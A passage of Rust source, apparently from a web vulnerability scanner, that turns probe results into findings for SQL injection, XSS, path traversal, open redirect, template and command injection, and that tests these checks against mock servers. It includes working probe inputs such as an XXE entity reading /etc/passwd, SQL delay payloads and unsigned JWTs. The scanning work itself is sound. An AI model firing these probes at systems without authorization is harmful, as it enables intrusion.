                    0 if ms >= DELAYS[0] * 900 => self.follow(
                        &probe,
                        Step::Sleep {
                            payload,
                            phase: 1,
                            slow_ms: ms,
                            quick_ms: 0,
                        },
                    ),
                    1 if ms + 3500 <= slow_ms => self.follow(
                        &probe,
                        Step::Sleep {
                            payload,
                            phase: 2,
                            slow_ms,
                            quick_ms: ms,
                        },
                    ),
                    2 if ms >= DELAYS[2] * 900 && ms >= quick_ms + 8000 => {
                        let database = SLEEPS[payload].0;
                        self.report(
                            &probe,
                            exchange,
                            Found {
                                title: "SQL injection (time-based)".into(),
                                severity: Severity::High,
                                confidence: Confidence::Firm,
                                description: format!(
                                    "A {database} delay in this parameter made the response \
                                     take as long as the delay asked for, three times: {} ms \
                                     for 5 seconds, {quick_ms} ms for none, and {ms} ms for \
                                     10. The value is run as part of an SQL query.",
                                    slow_ms
                                ),
                                remediation: "Use parameterised queries for every value that \
                                reaches the database.",
                                look_for: "Compare the response times for the 0, 5 and 10 \
                                second delays."
                                    .into(),
                                evidence: vec![
                                    (exchange, "request", value),
                                    (
                                        exchange,
                                        "timing",
                                        format!(
                                            "5 s: {slow_ms} ms, 0 s: {quick_ms} ms, 10 s: {ms} ms"
                                        ),
                                    ),
                                ],
                            },
                        );
                    }
                    _ => {}
                }
            }
            Step::Xss { marker } => {
                if self.checks.contains("stored-xss") {
                    self.left.insert(
                        marker.clone(),
                        Left {
                            base: Arc::clone(&probe.base),
                            point: probe.point.clone(),
                            value: value.clone(),
                            exchange,
                        },
                    );
                }
                let raw = format!("{marker}<x");
                let json_body = serde_json::from_str::<serde_json::Value>(text.trim()).is_ok();
                if media(response).contains("html")
                    && text.contains(&raw)
                    && json_body
                    && matches!(probe.point.place, Place::Json(_))
                {
                    // A JSON request cannot be forged by a form on another
                    // site without a CORS preflight, so this is not the
                    // usual reflected XSS: report the content type instead.
                    let as_json = Probe {
                        base: Arc::clone(&probe.base),
                        point: probe.point.clone(),
                        check: "json-as-html",
                        step: probe.step.clone(),
                    };
                    self.report(
                        &as_json,
                        exchange,
                        Found {
                            title: "Input reflected in JSON served as HTML".into(),
                            severity: Severity::Low,
                            confidence: Confidence::Firm,
                            description: "A JSON response that repeats this parameter unencoded is sent with an HTML content type. The request takes a JSON body, which another site cannot send without a CORS preflight, so it is not directly exploitable as cross-site scripting; it becomes so if the endpoint also accepts form or query input, or if CORS allows other origins.".into(),
                            remediation: "Send JSON as application/json, and add X-Content-Type-Options: nosniff.",
                            look_for: format!("Look for `{raw}` in a response with a text/html content type."),
                            evidence: vec![
                                (exchange, "request", value),
                                (exchange, "response", around(&text, &raw)),
                            ],
                        },
                    );
                } else if media(response).contains("html") && text.contains(&raw) {
                    self.report(
                        &probe,
                        exchange,
                        Found {
                            title: "Reflected cross-site scripting".into(),
                            severity: Severity::High,
                            confidence: Confidence::Firm,
                            description: "A probe containing `<` was reflected into an HTML \
                            response without being encoded, so a script can be injected \
                            into the page."
                                .into(),
                            remediation: "Encode user input for the context it is written into \
                            (HTML body, attribute, script), and add a Content-Security-Policy.",
                            look_for: format!("Look for `{raw}` unencoded in the HTML response."),
                            evidence: vec![
                                (exchange, "request", value),
                                (exchange, "response", around(&text, &raw)),
                            ],
                        },
                    );
                }
            }
            Step::SqlQuote => {
                if let Some(error) = sql_error(&text)
                    && sql_error(&base.baseline).is_none()
                {
                    self.follow(
                        &probe,
                        Step::SqlEscaped {
                            error,
                            first: exchange.unwrap_or(base.exchange),
                        },
                    );
                } else if server_error(status) && !server_error(base.baseline_status) {
                    self.follow(
                        &probe,
                        Step::QuoteEven {
                            first: exchange.unwrap_or(base.exchange),
                        },
                    );
                }
            }
            Step::QuoteEven { first } => {
                if !server_error(status) {
                    self.follow(
                        &probe,
                        Step::QuoteOdd {
                            first,
                            even: exchange,
                        },
                    );
                }
            }
            Step::QuoteOdd { first, even } => {
                if server_error(status) {
                    self.report(
                        &probe,
                        exchange,
                        Found {
                            title: "Possible SQL injection".into(),
                            severity: Severity::High,
                            confidence: Confidence::Tentative,
                            description: "One and three quotes in this parameter make the server \
                            fail, and two quotes do not, so a quote breaks something the value \
                            is placed in, most likely an SQL query. No database message was \
                            shown, so check it by hand."
                                .into(),
                            remediation: "Use parameterised queries for every value that reaches \
                            the database.",
                            look_for: "`'` and `'''` give a server error; `''` does not.".into(),
                            evidence: vec![
                                (Some(first), "response", "server error after `'`".into()),
                                (even, "response", "no server error after `''`".into()),
                                (exchange, "request", value),
                            ],
                        },
                    );
                }
            }
            Step::SqlEscaped { error, first } => {
                if sql_error(&text).is_none() {
                    self.report(
                        &probe,
                        exchange,
                        Found {
                            title: "SQL injection".into(),
                            severity: Severity::High,
                            confidence: Confidence::Firm,
                            description: "A single quote in this parameter causes a database \
                            error and two quotes do not, so the value is placed in an SQL \
                            query without being escaped."
                                .into(),
                            remediation: "Use parameterised queries for every value that reaches \
                            the database.",
                            look_for: "A trailing `'` gives the SQL error; `''` does not."
                                .to_string(),
                            evidence: vec![
                                (Some(first), "response", error),
                                (exchange, "request", value),
                            ],
                        },
                    );
                }
            }
            Step::BoolTrue { round, numeric } => {
                if alike(
                    status,
                    text.len(),
                    base.baseline_status,
                    base.baseline.len(),
                ) {
                    self.follow(
                        &probe,
                        Step::BoolFalse {
                            round,
                            numeric,
                            true_len: text.len(),
                        },
                    );
                }
            }
            Step::BoolFalse {
                round,
                numeric,
                true_len,
            } => {
                let differs = !alike(status, text.len(), base.baseline_status, true_len);
                if differs && round == 0 {
                    // Ask again, so a page that changes on its own does
                    // not count.
                    self.follow(&probe, Step::BoolTrue { round: 1, numeric });
                } else if differs {
                    self.report(
                        &probe,
                        exchange,
                        Found {
                            title: "SQL injection (boolean)".into(),
                            severity: Severity::High,
                            confidence: Confidence::Firm,
                            description: "Adding a condition that is always true leaves the \
                            response as it was, and one that is always false changes it, \
                            twice in a row. The value is evaluated as part of an SQL query."
                                .into(),
                            remediation: "Use parameterised queries for every value that reaches \
                            the database.",
                            look_for: "Compare the responses to the true and false conditions."
                                .into(),
                            evidence: vec![(exchange, "request", value)],
                        },
                    );
                }
            }
            Step::Traversal { .. } => {
                for (sign, file) in FILE_SIGNS {
                    if text.contains(sign) && !base.baseline.contains(sign) {
                        self.report(
                            &probe,
                            exchange,
                            Found {
                                title: "Path traversal".into(),
                                severity: Severity::High,
                                confidence: Confidence::Certain,
                                description: format!(
                                    "A path in this parameter returned the contents of {file}, a \
                                 file outside the application."
                                ),
                                remediation: "Map user input to a fixed list of files, or resolve \
                                the path and check it stays inside the allowed directory.",
                                look_for: format!("Look for `{sign}` in the response."),
                                evidence: vec![
                                    (exchange, "request", value.clone()),
                                    (exchange, "response", around(&text, sign)),
                                ],
                            },
                        );
                        break;
                    }
                }
            }
            Step::Redirect { .. } => {
                let (headers, _) = split_message(response);
                let location = header_values(headers, "location")
                    .next()
                    .unwrap_or_default();
                let to_us = Url::parse(&location)
                    .or_else(|_| Url::parse(&format!("https:{location}")))
                    .is_ok_and(|u| {
                        u.host_str().is_some_and(|h| {
                            h == REDIRECT_HOST || h.ends_with(&format!(".{REDIRECT_HOST}"))
                        })
                    });
                let oauth =
                    probe.point.name == "redirect_uri" && is_oauth_authorization(&base.request);
                if status.is_some_and(|s| (300..400).contains(&s)) && to_us && oauth {
                    let as_oauth = Probe {
                        base: Arc::clone(&probe.base),
                        point: probe.point.clone(),
                        check: "oauth-redirect-uri",
                        step: probe.step.clone(),
                    };
                    self.report(
                        &as_oauth,
                        exchange,
                        Found {
                            title: "OAuth redirect_uri not checked".into(),
                            severity: Severity::High,
                            confidence: Confidence::Certain,
                            description: "The authorization server sends the user on to an \
                            address it should not accept as this client's redirect_uri. The \
                            authorization code or token goes with it, so a link to this \
                            address hands an attacker the user's account."
                                .into(),
                            remediation: "Compare redirect_uri with the client's registered \
                            addresses exactly, not by prefix or by what it contains.",
                            look_for: format!("The response redirects to {REDIRECT_HOST}."),
                            evidence: vec![
                                (exchange, "request", value),
                                (exchange, "response", format!("Location: {location}")),
                            ],
                        },
                    );
                } else if status.is_some_and(|s| (300..400).contains(&s)) && to_us {
                    self.report(
                        &probe,
                        exchange,
                        Found {
                            title: "Open redirect".into(),
                            severity: Severity::Medium,
                            confidence: Confidence::Certain,
                            description: "The application redirects to any address given in this \
                            parameter, which lends its name to phishing links and can leak \
                            tokens in redirects."
                                .into(),
                            remediation: "Redirect only to relative paths or to a fixed list of \
                            allowed hosts.",
                            look_for: format!("The response redirects to {REDIRECT_HOST}."),
                            evidence: vec![
                                (exchange, "request", value),
                                (exchange, "response", format!("Location: {location}")),
                            ],
                        },
                    );
                }
            }
            Step::Template {
                syntax,
                round,
                first,
            } => {
                let (_, _, answer) = product(round);
                let sign = format!("kr{answer}kr");
                if text.contains(&sign) && !base.baseline.contains(&sign) {
                    if round == 0 {
                        self.follow(
                            &probe,
                            Step::Template {
                                syntax,
                                round: 1,
                                first: exchange,
                            },
                        );
                    } else {
                        self.report(
                            &probe,
                            exchange,
                            Found {
                                title: "Server-side template injection".into(),
                                severity: Severity::High,
                                confidence: Confidence::Certain,
                                description: format!(
                                    "Two different `{syntax}` expressions in this parameter were \
                                 evaluated by the server's template engine. Template \
                                 injection often leads to running code on the server."
                                ),
                                remediation: "Never build templates from user input; pass input \
                                to templates as data.",
                                look_for: format!("Look for `{sign}` in the response."),
                                evidence: vec![
                                    (first, "response", "kr1337kr".to_string()),
                                    (exchange, "response", around(&text, &sign)),
                                ],
                            },
                        );
                    }
                }
            }
            Step::Command {
                separator,
                round,
                first,
            } => {
                let (_, _, answer) = product(round);
                let sign = format!("kr{answer}kr");
                if text.contains(&sign) && !base.baseline.contains(&sign) {
                    if round == 0 {
                        self.follow(
                            &probe,
                            Step::Command {
                                separator,
                                round: 1,
                                first: exchange,
                            },
                        );
                    } else {
                        self.report(
                            &probe,
                            exchange,
                            Found {
                                title: "OS command injection".into(),
                                severity: Severity::Critical,
                                confidence: Confidence::Certain,
                                description: "Two shell arithmetic probes appended to this \
                                parameter were run by a shell on the server, so anyone can \
                                run commands there."
                                    .into(),
                                remediation: "Do not pass user input to a shell; call programs \
                                with an argument list and validate input against an allow \
                                list.",
                                look_for: format!("Look for `{sign}` in the response."),
                                evidence: vec![
                                    (first, "response", "kr1337kr".to_string()),
                                    (exchange, "response", around(&text, &sign)),
                                ],
                            },
                        );
                    }
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn points_come_from_the_query_form_and_json() {
        let get = b"GET /s?q=shoes&page=2 HTTP/1.1\r\nHost: a\r\n\r\n";
        let names: Vec<_> = points(get).into_iter().map(|p| p.name).collect();
        assert_eq!(names, ["q", "page"]);
        let form = b"POST /l HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 13\r\n\r\nuser=a&pass=b";
        assert_eq!(points(form).len(), 2);
        let json = b"POST /j HTTP/1.1\r\nContent-Type: application/json\r\n\r\n{\"id\":5,\"tags\":[1],\"name\":\"x\"}";
        let names: Vec<_> = points(json).into_iter().map(|p| p.name).collect();
        assert_eq!(names, ["id", "name", "tags[0]"]);
    }

    fn named(points: &[Point]) -> Vec<String> {
        points
            .iter()
            .map(|p| format!("{}:{}", p.place.as_str(), p.name))
            .collect()
    }

    #[test]
    fn cookies_headers_and_nested_json_are_points() {
        let request = b"POST /api/order HTTP/1.1\r\nHost: a\r\nUser-Agent: test\r\nCookie: _ga=1; lang=en; sid=abc\r\nContent-Type: application/json\r\n\r\n{\"user\":{\"name\":\"ann\"},\"items\":[{\"id\":3}]}";
        let all = points(request);
        assert_eq!(
            named(&all),
            [
                "path:segment 2",
                "JSON:items[0].id",
                "JSON:user.name",
                "header:User-Agent",
                "cookie:lang",
                "cookie:sid"
            ]
        );
        let find = |n: &str| {
            all.iter()
                .find(|p| format!("{}:{}", p.place.as_str(), p.name) == n)
                .expect("point")
                .clone()
        };
        let out = String::from_utf8(inject(request, &find("JSON:user.name"), "x'")).expect("text");
        assert!(
            out.ends_with("{\"items\":[{\"id\":3}],\"user\":{\"name\":\"x'\"}}"),
            "{out}"
        );
        let out = String::from_utf8(inject(request, &find("cookie:lang"), "en' ;x")).expect("text");
        assert!(
            out.contains("Cookie: _ga=1; lang=en'%20%3Bx; sid=abc\r\n"),
            "{out}"
        );
        let out =
            String::from_utf8(inject(request, &find("header:User-Agent"), "t'")).expect("text");
        assert!(out.contains("User-Agent: t'\r\n"), "{out}");
    }

    #[test]
    fn redirect_probes_try_ways_around_allow_lists() {
        let original = "https://github.com/shop";
        let values: Vec<_> = (0..REDIRECTS)
            .filter_map(|v| redirect_value(original, v))
            .collect();
        assert_eq!(values.len(), REDIRECTS);
        assert!(values.contains(&format!("https://{REDIRECT_HOST}/?{original}")));
        assert!(values.contains(&format!("https://github.com@{REDIRECT_HOST}/")));
        assert_eq!(redirect_value("/home", 3), None);
        assert!(contains_number("total 700021 items", "700021"));
        assert!(!contains_number("id 17000213", "700021"));
    }

    fn test_store() -> Arc<Store> {
        Arc::new(
            Store::create(
                &std::env::temp_dir().join(format!("kr-{}", uuid::Uuid::new_v4())),
                "t",
            )
            .expect("store"),
        )
    }

    /// Sends every probe to `server`, which answers with a response and
    /// how long it took, until the scan has nothing left.
    fn drive(work: &mut ScanWork, mut server: impl FnMut(&[u8]) -> (Vec<u8>, u64)) -> usize {
        let mut sent = 0;
        while let Some(planned) = work.next() {
            let (response, ms) = server(&planned.request);
            let mut result = JobResult {
                seq: sent,
                exchange: Some(ExchangeId::new()),
                payloads: planned.payloads.clone(),
                status: status_of(&response),
                length: None,
                duration_ms: Some(ms),
                error: None,
                matches: Vec::new(),
                extracts: Vec::new(),
            };
            sent += 1;
            work.finished(&mut result, "", &response);
        }
        usize::try_from(sent).unwrap_or(usize::MAX)
    }

    fn reported(work: &ScanWork) -> Vec<String> {
        let mut out: Vec<String> = work
            .reported
            .iter()
            .map(|(check, _, point)| format!("{check} {point}"))
            .collect();
        out.sort();
        out
    }

    #[test]
    fn time_based_injection_needs_three_matching_delays() {
        let checks: HashSet<&'static str> = ["sql-injection-time"].into_iter().collect();
        let request = b"GET /item?id=1 HTTP/1.1\r\nHost: a\r\n\r\n".to_vec();
        let ok = b"HTTP/1.1 200 OK\r\n\r\nok".to_vec();

        let mut work = ScanWork::new(test_store(), None, None);
        work.add(
            ExchangeId::new(),
            "http://a.test/item?id=1",
            "GET",
            request.clone(),
            Some(&ok),
            &checks,
        );
        drive(&mut work, |r| {
            let text = String::from_utf8_lossy(r);
            let ms = if text.contains("SLEEP%285%29") {
                5_100
            } else if text.contains("SLEEP%2810%29") {
                10_100
            } else {
                40
            };
            (ok.clone(), ms)
        });
        assert_eq!(reported(&work), ["sql-injection-time query:id"]);

        // A page that is always slow is not injectable.
        let mut work = ScanWork::new(test_store(), None, None);
        work.add(
            ExchangeId::new(),
            "http://a.test/item?id=1",
            "GET",
            request,
            Some(&ok),
            &checks,
        );
        drive(&mut work, |_| (ok.clone(), 6_000));
        assert!(reported(&work).is_empty());
    }

    #[test]
    fn stored_values_are_found_on_other_pages() {
        let checks: HashSet<&'static str> = ["stored-xss", "stored-template-injection"]
            .into_iter()
            .collect();
        let post = b"POST /book HTTP/1.1\r\nHost: a\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 6\r\n\r\nmsg=hi".to_vec();
        let get = b"GET /book HTTP/1.1\r\nHost: a\r\n\r\n".to_vec();
        let page = |entries: &[String]| {
            let body = format!("<html>{}</html>", entries.join("<br>"));
            format!("HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n{body}").into_bytes()
        };
        let mut work = ScanWork::new(test_store(), None, None);
        work.add(
            ExchangeId::new(),
            "http://a.test/book",
            "POST",
            post,
            Some(b"HTTP/1.1 200 OK\r\n\r\nsaved"),
            &checks,
        );
        work.add(
            ExchangeId::new(),
            "http://a.test/book",
            "GET",
            get,
            Some(&page(&[])),
            &checks,
        );

        // A guestbook that shows each message as written, and evaluates a
        // message that is only a `{{7*N}}` expression.
        let mut book: Vec<String> = Vec::new();
        drive(&mut work, |r| {
            let text = String::from_utf8_lossy(r).into_owned();
            if text.starts_with("POST") {
                let body = text.split("\r\n\r\n").nth(1).unwrap_or_default();
                let msg = pairs(body)
                    .into_iter()
                    .find(|(k, _)| k == "msg")
                    .map(|(_, v)| v)
                    .unwrap_or_default();
                let shown = msg
                    .strip_prefix("{{7*")
                    .and_then(|m| m.strip_suffix("}}"))
                    .and_then(|n| n.parse::<u64>().ok())
                    .map_or(msg.clone(), |n| (7 * n).to_string());
                book.push(shown);
                (b"HTTP/1.1 200 OK\r\n\r\nsaved".to_vec(), 20)
            } else {
                (page(&book), 20)
            }
        });
        assert_eq!(
            reported(&work),
            ["stored-template-injection body:msg", "stored-xss body:msg"]
        );
    }

    #[test]
    fn a_cookie_is_tested_once_per_host() {
        let checks: HashSet<&'static str> = ["sql-injection-error"].into_iter().collect();
        let mut work = ScanWork::new(test_store(), None, None);
        let request = |path: &str| {
            format!("GET {path}?q=1 HTTP/1.1\r\nHost: a\r\nCookie: lang=en\r\n\r\n").into_bytes()
        };
        let first = work.add(
            ExchangeId::new(),
            "http://a.test/a?q=1",
            "GET",
            request("/a"),
            None,
            &checks,
        );
        let second = work.add(
            ExchangeId::new(),
            "http://a.test/b?q=1",
            "GET",
            request("/b"),
            None,
            &checks,
        );
        assert_eq!((first, second), (2, 1));
    }

    #[test]
    fn injecting_changes_only_one_value() {
        let get = b"GET /s?q=shoes&page=2 HTTP/1.1\r\nHost: a\r\n\r\n";
        let point = &points(get)[0];
        assert_eq!(
            inject(get, point, "a'<b"),
            b"GET /s?q=a%27%3Cb&page=2 HTTP/1.1\r\nHost: a\r\n\r\n"
        );
        let form = b"POST /l HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 13\r\n\r\nuser=a&pass=b";
        let point = &points(form)[1];
        let out = String::from_utf8(inject(form, point, "xyz")).expect("text");
        assert!(
            out.ends_with("Content-Length: 15\r\n\r\nuser=a&pass=xyz"),
            "{out}"
        );
    }

    #[test]
    fn path_segments_are_points_and_take_probes() {
        let get = b"GET /api/users/ann/posts?x=1 HTTP/1.1\r\nHost: a\r\n\r\n";
        let names: Vec<_> = points(get).into_iter().map(|p| p.name).collect();
        assert_eq!(names, ["segment 4", "segment 3", "segment 2", "x"]);
        let ann = points(get)
            .into_iter()
            .find(|p| p.name == "segment 3")
            .expect("segment");
        assert_eq!(ann.value, "ann");
        assert_eq!(
            inject(get, &ann, "ann'<x"),
            b"GET /api/users/ann%27%3Cx/posts?x=1 HTTP/1.1\r\nHost: a\r\n\r\n"
        );
        let absolute = b"GET http://a.test/v1/items/42 HTTP/1.1\r\n\r\n";
        let first = &points(absolute)[0];
        assert_eq!(
            (first.name.as_str(), first.value.as_str()),
            ("segment 3", "42")
        );
        assert_eq!(
            inject(absolute, first, "42'"),
            b"GET http://a.test/v1/items/42%27 HTTP/1.1\r\n\r\n"
        );
        assert!(points(b"GET /index.php HTTP/1.1\r\n\r\n").is_empty());
    }

    #[test]
    fn a_failed_probe_is_not_evidence() {
        let store = Arc::new(
            Store::create(
                &std::env::temp_dir().join(format!("kr-{}", uuid::Uuid::new_v4())),
                "t",
            )
            .expect("store"),
        );
        let mut work = ScanWork::new(store, None, None);
        let checks: HashSet<&'static str> = ["sql-injection-error"].into_iter().collect();
        let request = b"GET /item?id=1 HTTP/1.1\r\nHost: a\r\n\r\n".to_vec();
        let baseline: &[u8] = b"HTTP/1.1 200 OK\r\n\r\nok";
        work.add(
            ExchangeId::new(),
            "http://a.test/item?id=1",
            "GET",
            request,
            Some(baseline),
            &checks,
        );
        let quote = work.next().expect("quote probe");
        let result = |p: &Planned, error: Option<&str>| JobResult {
            seq: 0,
            exchange: Some(ExchangeId::new()),
            payloads: p.payloads.clone(),
            status: None,
            length: None,
            duration_ms: None,
            error: error.map(str::to_string),
            matches: Vec::new(),
            extracts: Vec::new(),
        };
        let error_page = b"HTTP/1.1 500 Error\r\n\r\nYou have an error in your SQL syntax";
        work.finished(&mut result(&quote, None), "", error_page);
        let escaped = work.next().expect("escaped probe");
        // The escaped probe fails to send: no finding may come of it.
        work.finished(
            &mut result(&escaped, Some("could not connect to a.test:80")),
            "",
            b"",
        );
        assert!(work.reported.is_empty());
    }

    #[test]
    fn xml_elements_are_points_and_take_entities() {
        let request = b"POST /api HTTP/1.1\r\nHost: a\r\nContent-Type: application/xml\r\nContent-Length: 1\r\n\r\n<?xml version=\"1.0\"?><order><id>7</id><note a=\"1\">hi &amp; bye</note></order>";
        let all = points(request);
        assert_eq!(named(&all), ["XML:id", "XML:note"]);
        assert_eq!(all[1].value, "hi & bye");
        let out = String::from_utf8(inject(request, &all[1], "x'<y")).expect("text");
        assert!(
            out.ends_with("<note a=\"1\">x'&lt;y</note></order>"),
            "{out}"
        );
        let head_end = find_head_end(request).expect("head");
        let body = String::from_utf8_lossy(&request[head_end..]).into_owned();
        assert_eq!(
            with_entity(&body, 1, "file:///etc/passwd").expect("entity"),
            "<?xml version=\"1.0\"?><!DOCTYPE order [<!ENTITY kxe SYSTEM \"file:///etc/passwd\">]><order><id>&kxe;</id><note a=\"1\">hi &amp; bye</note></order>"
        );
    }

    #[test]
    fn an_entity_that_reads_a_file_is_xxe() {
        let checks: HashSet<&'static str> = ["xxe"].into_iter().collect();
        let request = b"POST /api HTTP/1.1\r\nHost: a\r\nContent-Type: text/xml\r\nContent-Length: 1\r\n\r\n<r><q>x</q></r>".to_vec();
        let mut work = ScanWork::new(test_store(), None, None);
        work.add(
            ExchangeId::new(),
            "http://a.test/api",
            "POST",
            request,
            Some(b"HTTP/1.1 200 OK\r\n\r\nx"),
            &checks,
        );
        drive(&mut work, |r| {
            let text = String::from_utf8_lossy(r);
            let body = if text.contains("SYSTEM \"file:///etc/passwd\"") && text.contains("&kxe;") {
                "root:x:0:0:root:/root:/bin/sh"
            } else {
                "x"
            };
            (format!("HTTP/1.1 200 OK\r\n\r\n{body}").into_bytes(), 10)
        });
        assert_eq!(reported(&work), ["xxe XML:q"]);
    }

    /// Runs the token probes against a server that accepts what `accepts`
    /// says, and refuses the rest.
    fn jwt_scan(accepts: impl Fn(&str) -> bool) -> Vec<String> {
        let token = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl";
        let checks: HashSet<&'static str> = ["jwt-signature"].into_iter().collect();
        let request =
            format!("GET /me HTTP/1.1\r\nHost: a\r\nAuthorization: Bearer {token}\r\n\r\n")
                .into_bytes();
        let ok = b"HTTP/1.1 200 OK\r\n\r\nyou are user 1".to_vec();
        let mut work = ScanWork::new(test_store(), None, None);
        work.add(
            ExchangeId::new(),
            "http://a.test/me",
            "GET",
            request,
            Some(&ok),
            &checks,
        );
        drive(&mut work, |r| {
            let text = String::from_utf8_lossy(r);
            let sent = text
                .lines()
                .find_map(|l| l.strip_prefix("Authorization: Bearer "))
                .unwrap_or_default()
                .trim()
                .to_string();
            if accepts(&sent) {
                (ok.clone(), 10)
            } else {
                (b"HTTP/1.1 401 Unauthorized\r\n\r\nno".to_vec(), 10)
            }
        });
        reported(&work)
    }

    #[test]
    fn token_checks_need_the_server_to_refuse_a_bad_token() {
        let original = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2lnbmF0dXJl";
        // Checks the signature: nothing to report.
        assert!(jwt_scan(|t| t == original).is_empty());
        // Reads the claims without checking the signature.
        assert_eq!(
            jwt_scan(|t| t.matches('.').count() == 2),
            ["jwt-signature header:Authorization"]
        );
        // Accepts unsigned tokens.
        assert_eq!(
            jwt_scan(|t| t == original || t.starts_with(NONE_HEADER)),
            ["jwt-signature header:Authorization"]
        );
        // Needs no token at all: not a token flaw.
        assert!(jwt_scan(|_| true).is_empty());
    }

    #[test]
    fn a_forwarded_host_in_links_is_reported_once_per_host() {
        let checks: HashSet<&'static str> = ["host-header-injection"].into_iter().collect();
        let mut work = ScanWork::new(test_store(), None, None);
        for path in ["/a", "/b"] {
            let request = format!("GET {path} HTTP/1.1\r\nHost: a.test\r\n\r\n").into_bytes();
            work.add(
                ExchangeId::new(),
                &format!("http://a.test{path}"),
                "GET",
                request,
                Some(b"HTTP/1.1 200 OK\r\n\r\n<a href=\"http://a.test/x\">"),
                &checks,
            );
        }
        drive(&mut work, |r| {
            let text = String::from_utf8_lossy(r);
            let host = text
                .lines()
                .find_map(|l| l.strip_prefix("X-Forwarded-Host: "))
                .unwrap_or("a.test")
                .trim()
                .to_string();
            (
                format!("HTTP/1.1 200 OK\r\n\r\n<a href=\"http://{host}/x\">").into_bytes(),
                10,
            )
        });
        assert_eq!(
            reported(&work),
            ["host-header-injection header:X-Forwarded-Host"]
        );
    }

    fn header<'a>(request: &'a str, name: &str) -> Option<&'a str> {
        request.lines().find_map(|l| {
            let (k, v) = l.split_once(':')?;
            k.trim().eq_ignore_ascii_case(name).then(|| v.trim())
        })
    }

    #[test]
    fn a_cached_page_built_from_a_header_is_poisoning() {
        let checks: HashSet<&'static str> = ["web-cache-poisoning"].into_iter().collect();
        let page = |host: &str| {
            format!("HTTP/1.1 200 OK\r\nX-Cache: MISS\r\nContent-Type: text/html\r\n\r\n<a href=\"//{host}/x\">x</a>")
                .into_bytes()
        };
        for caching in [true, false] {
            let mut work = ScanWork::new(test_store(), None, None);
            let request = b"GET /home HTTP/1.1\r\nHost: a.test\r\n\r\n".to_vec();
            work.add(
                ExchangeId::new(),
                "http://a.test/home",
                "GET",
                request,
                Some(&page("a.test")),
                &checks,
            );
            let mut cache: HashMap<String, Vec<u8>> = HashMap::new();
            drive(&mut work, |r| {
                let text = String::from_utf8_lossy(r).into_owned();
                let target = text.split(' ').nth(1).unwrap_or("/").to_string();
                if caching && let Some(hit) = cache.get(&target) {
                    return (hit.clone(), 5);
                }
                let host = header(&text, "X-Forwarded-Host").unwrap_or("a.test");
                let answer = page(host);
                cache.insert(target, answer.clone());
                (answer, 5)
            });
            let expected: &[&str] = if caching {
                &["web-cache-poisoning header:X-Forwarded-Host"]
            } else {
                &[]
            };
            assert_eq!(reported(&work), expected, "caching: {caching}");
        }
    }

    #[test]
    fn smuggling_needs_slow_probes_around_a_quick_control() {
        let checks: HashSet<&'static str> = ["request-smuggling"].into_iter().collect();
        let run = |server: &dyn Fn(&str) -> u64| {
            let mut work = ScanWork::new(test_store(), None, None);
            let request = b"GET / HTTP/1.1\r\nHost: a.test\r\n\r\n".to_vec();
            work.add(
                ExchangeId::new(),
                "http://a.test/",
                "GET",
                request,
                Some(b"HTTP/1.1 200 OK\r\n\r\nok"),
                &checks,
            );
            let mut sent = Vec::new();
            drive(&mut work, |r| {
                let text = String::from_utf8_lossy(r).into_owned();
                sent.push(text.clone());
                (b"HTTP/1.1 200 OK\r\n\r\nok".to_vec(), server(&text))
            });
            (reported(&work), sent)
        };
        // The back end waits for a chunk the front end never forwards.
        let (found, _) = run(&|r| {
            if r.contains("Transfer-Encoding: chunked") && r.contains("Content-Length: 4") {
                10_000
            } else {
                30
            }
        });
        assert_eq!(found, ["request-smuggling header:Transfer-Encoding"]);
        // Nothing hangs: all three probes are tried, TE.CL last.
        let (found, sent) = run(&|_| 30);
        assert!(found.is_empty());
        assert_eq!(sent.len(), 3);
        assert!(sent[2].contains("Content-Length: 6"));
        // Everything is slow: the control shows it is the server.
        let (found, _) = run(&|_| 6_000);
        assert!(found.is_empty());
    }

    #[test]
    fn an_authorization_server_that_follows_any_redirect_uri() {
        let checks: HashSet<&'static str> = ["open-redirect", "oauth-redirect-uri"]
            .into_iter()
            .collect();
        let mut work = ScanWork::new(test_store(), None, None);
        let target =
            "/authorize?response_type=code&client_id=app&redirect_uri=https%3A%2F%2Fapp.test%2Fcb";
        let request = format!("GET {target} HTTP/1.1\r\nHost: id.test\r\n\r\n").into_bytes();
        work.add(
            ExchangeId::new(),
            &format!("https://id.test{target}"),
            "GET",
            request,
            Some(b"HTTP/1.1 302 Found\r\nLocation: https://app.test/cb?code=1\r\n\r\n"),
            &checks,
        );
        drive(&mut work, |r| {
            let text = String::from_utf8_lossy(r).into_owned();
            let line = text.lines().next().unwrap_or_default();
            let query = line
                .split(' ')
                .nth(1)
                .and_then(|t| t.split_once('?'))
                .map(|(_, q)| q)
                .unwrap_or_default();
            let to = pairs(query)
                .into_iter()
                .find(|(k, _)| k == "redirect_uri")
                .map(|(_, v)| v)
                .unwrap_or_default();
            (
                format!("HTTP/1.1 302 Found\r\nLocation: {to}?code=1\r\n\r\n").into_bytes(),
                5,
            )
        });
        assert_eq!(reported(&work), ["oauth-redirect-uri query:redirect_uri"]);
    }

    #[test]
    fn similar_responses() {
        assert!(alike(Some(200), 1000, Some(200), 1010));
        assert!(!alike(Some(200), 1000, Some(200), 800));
        assert!(!alike(Some(200), 1000, Some(404), 1000));
    }
}
